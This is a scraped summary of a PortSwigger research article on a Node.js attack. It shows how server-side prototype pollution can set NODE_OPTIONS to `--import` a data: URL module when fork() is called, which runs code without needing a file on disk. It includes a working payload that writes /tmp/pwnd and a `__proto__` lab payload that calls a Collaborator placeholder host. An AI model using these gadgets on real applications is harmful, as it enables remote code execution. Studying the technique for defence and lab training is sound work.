---
title: "Exploiting prototype pollution in Node without the filesystem"
author: Gareth Heyes (PortSwigger Research)
url: https://portswigger.net/research/exploiting-prototype-pollution-in-node-without-the-filesystem
date_published: 2023-03-23
date_scraped: 2026-12-23
platform: portswigger
disclosed_report: none
bounty: not stated
vuln_class: prototype-pollution
---

<!-- Raw scraped text below. Source material, never copied verbatim into skills. -->

# Exploiting prototype pollution in Node without the filesystem (Heyes, 2023)

After detecting SSPP, the path to RCE is a sink like `fork()`. Fork is usually exploited via `--require`
(needs a file on disk) or env vars. This technique needs NO local file.

## --import command-line flag (Node >= 19.0.0)
`--import` specifies a module to load, and accepts a data: URL -> arbitrary JS with nothing on disk:
`--import='data:text/javascript,console.log(1337)'`
(Bentkowski first did the equivalent client-side with `import()` + data: in Chrome.) At time of
writing this was also allowed inside `NODE_OPTIONS`. Node devs deemed it "not an entrypoint security
issue".

## Arbitrary code via fork()
```
let {fork} = require('child_process');
Object.prototype.NODE_OPTIONS = "--import=\"data:text/javascript,import fs from 'node:fs';fs.writeFile('/tmp/pwnd','pwnd',x=>1)\"";
fork("test2.js");
```
Loads the Node fs module via a data: URL and writes /tmp/pwnd.

## Against the Academy "RCE via SSPP" (fork) lab
```
"__proto__":{
  "NODE_OPTIONS": "--import=\"data:text/javascript,import dns from 'node:dns';dns.lookup('YOUR_COLLABORATOR_ID.oastify.com', x=>1)\""
}
```
Creates a DNS interaction when `--import` fires; swap the body for a real command to solve.

Significance: modern Node RCE gadget that sidesteps the need for a writable file (older `--require
/proc/self/environ` style still works too).
